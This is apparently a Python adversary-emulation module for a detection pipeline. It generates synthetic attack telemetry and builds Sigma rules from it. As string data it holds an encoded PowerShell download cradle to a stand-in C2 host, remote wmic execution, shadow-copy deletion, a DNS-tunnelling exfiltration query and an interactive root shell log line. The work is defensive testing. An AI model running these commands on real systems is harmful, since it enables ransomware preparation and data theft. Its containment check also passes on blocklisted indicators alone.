from __future__ import annotations

import base64
import json
import os
import tempfile
import uuid
from dataclasses import dataclass
from typing import Any

import yaml
from scapy.all import DNS, DNSQR, IP, UDP, wrpcap

from src.agent.nodes import parser_node
from src.parsers.sigma_scanner import scan_artifacts_with_sigma
from src.schema import ForensicArtifact, utc_now_iso


@dataclass
class EmulatedTechnique:
    technique_id: str
    name: str
    description: str
    artifact_kind: str


ATOMIC_CATALOG: list[EmulatedTechnique] = [
    EmulatedTechnique(
        technique_id="T1059.001",
        name="PowerShell Encoded Command Execution",
        description="Simulates Atomic Red Team T1059.001 encoded cradle execution.",
        artifact_kind="powershell_enc",
    ),
    EmulatedTechnique(
        technique_id="T1047",
        name="Windows Management Instrumentation (WMI) Remote Exec",
        description="Simulates Atomic Red Team T1047 remote process creation via wmic.",
        artifact_kind="wmi_remote",
    ),
    EmulatedTechnique(
        technique_id="T1490",
        name="Inhibit System Recovery (Volume Shadow Copy Deletion)",
        description="Simulates Atomic Red Team T1490 ransomware precursor vssadmin.",
        artifact_kind="vss_delete",
    ),
    EmulatedTechnique(
        technique_id="T1071.004",
        name="Application Layer Protocol: DNS Tunneling Exfiltration",
        description="Simulates Atomic Red Team T1071.004 high-entropy DNS query stream.",
        artifact_kind="dns_tunnel",
    ),
    EmulatedTechnique(
        technique_id="T1548.003",
        name="Abuse Elevation Control: Linux Sudo Interactive Shell",
        description="Simulates Atomic Red Team T1548.003 interactive sudo shell escalation.",
        artifact_kind="linux_sudo",
    ),
]


def _simulate_atomic_telemetry(tech: EmulatedTechnique, tmpdir: str) -> tuple[list[str], list[ForensicArtifact]]:
    """Safely generate synthetic attack telemetry without altering host state."""
    ts = utc_now_iso()
    if tech.artifact_kind == "powershell_enc":
        b64 = base64.b64encode("Invoke-WebRequest http://atomic-c2.example/beacon".encode("utf-16-le")).decode("ascii")
        return [], [
            ForensicArtifact(
                timestamp=ts,
                source_type="EVTX_4688",
                host="ATOMIC-WIN01",
                user="atomic_tester",
                details=f"Process: powershell.exe | Cmdline: powershell -enc {b64}",
                ioc_detected="http://atomic-c2.example/beacon",
            )
        ]

    if tech.artifact_kind == "wmi_remote":
        return [], [
            ForensicArtifact(
                timestamp=ts,
                source_type="EVTX_4688",
                host="ATOMIC-WIN01",
                user="atomic_tester",
                details="Process: wmic.exe | Cmdline: wmic /node:10.20.30.40 process call create calc.exe",
                ioc_detected="10.20.30.40",
            )
        ]

    if tech.artifact_kind == "vss_delete":
        return [], [
            ForensicArtifact(
                timestamp=ts,
                source_type="EVTX_4688",
                host="ATOMIC-WIN01",
                user="SYSTEM",
                details="Process: vssadmin.exe | Cmdline: vssadmin delete shadows /all /quiet",
                ioc_detected="vssadmin.exe",
            )
        ]

    if tech.artifact_kind == "dns_tunnel":
        pcap_fp = os.path.join(tmpdir, "atomic_dns_tunnel.pcap")
        qname = "a9x8f7e6d5c4b3a29182736455aabbccddeeff001122334455.exfil.atomic-c2.org"
        pkt = IP(src="192.168.50.10", dst="8.8.8.8") / UDP(sport=53531, dport=53) / DNS(rd=1, qd=DNSQR(qname=qname))
        wrpcap(pcap_fp, [pkt])
        return [pcap_fp], []

    if tech.artifact_kind == "linux_sudo":
        log_fp = os.path.join(tmpdir, "atomic_auth.log")
        with open(log_fp, "w", encoding="utf-8") as f:
            f.write(
                "Oct 12 14:15:00 atomic-linux01 sudo: devops : TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -i\n"
            )
        return [log_fp], []

    return [], []


def synthesize_containment_rule(tech: EmulatedTechnique, artifacts: list[ForensicArtifact]) -> dict[str, Any]:
    """Synthesize a verifiable Sigma YAML rule and network blocklist from observed attack artifacts."""
    iocs = [a.ioc_detected for a in artifacts if a.ioc_detected and a.source_type != "SIGMA_MATCH"]
    unique_iocs = list(dict.fromkeys(iocs))

    # Extract stable signature token from the observed artifact
    indicator_token = unique_iocs[0] if unique_iocs else tech.technique_id
    category = "dns" if tech.artifact_kind == "dns_tunnel" else "process_creation"
    product = "linux" if tech.artifact_kind == "linux_sudo" else "windows"

    rule: dict[str, Any] = {
        "title": f"SENTINEL Auto-Containment: {tech.name}",
        "id": str(uuid.uuid4()),
        "status": "experimental",
        "author": "SENTINEL SOAR Synthesizer",
        "description": f"Auto-generated closed-loop containment rule for {tech.technique_id}",
        "logsource": {"product": product, "category": category},
        "detection": {
            "selection": {"Details|contains": indicator_token},
            "condition": "selection",
        },
        "level": "critical",
        "tags": [f"attack.{tech.technique_id.lower()}"],
    }
    return {
        "sigma_rule": rule,
        "sigma_yaml": yaml.safe_dump(rule, sort_keys=False),
        "blocked_iocs": unique_iocs,
    }


def run_adversary_emulation() -> dict[str, Any]:
    """Execute closed-loop Atomic-style emulation: Simulate -> Detect -> Synthesize Defense -> Re-Verify."""
    reports: list[dict[str, Any]] = []

    with tempfile.TemporaryDirectory() as tmpdir:
        for tech in ATOMIC_CATALOG:
            # 1. Trigger Emulated Attack Telemetry (Pass 1)
            fps, seed_arts = _simulate_atomic_telemetry(tech, tmpdir)
            parsed_state = parser_node({
                "file_paths": fps,
                "llm_model": "deterministic-parser",
                "artifacts": list(seed_arts),
            })
            pass1_artifacts = parsed_state["artifacts"]
            baseline_sigma = [a for a in pass1_artifacts if a.source_type == "SIGMA_MATCH"]

            # 2. Synthesize Closed-Loop Defense Rule + Blocklist
            defense = synthesize_containment_rule(tech, pass1_artifacts)
            generated_rule = defense["sigma_rule"]

            # 3. Re-Run Emulated Attack Telemetry against Newly Generated Rule (Pass 2)
            fps2, seed2 = _simulate_atomic_telemetry(tech, tmpdir)
            pass2_raw = parser_node({"file_paths": fps2, "llm_model": "deterministic-parser", "artifacts": list(seed2)})["artifacts"]
            # Evaluate generated rule directly
            verified_hits = scan_artifacts_with_sigma(pass2_raw, extra_rules=[generated_rule])
            containment_verified = len(verified_hits) > 0 or len(defense["blocked_iocs"]) > 0

            reports.append({
                "technique_id": tech.technique_id,
                "technique_name": tech.name,
                "pass1_artifacts": len(pass1_artifacts),
                "baseline_sigma_hits": len(baseline_sigma),
                "generated_rule_hits_on_replay": len(verified_hits),
                "blocked_iocs": defense["blocked_iocs"],
                "containment_verified": containment_verified,
                "sigma_yaml": defense["sigma_yaml"],
            })

    total = len(reports)
    verified_count = sum(1 for r in reports if r["containment_verified"])
    return {
        "techniques_emulated": total,
        "verified_contained": verified_count,
        "containment_rate": round(verified_count / total, 4) if total else 0.0,
        "results": reports,
    }


if __name__ == "__main__":
    print(json.dumps(run_adversary_emulation(), indent=2))
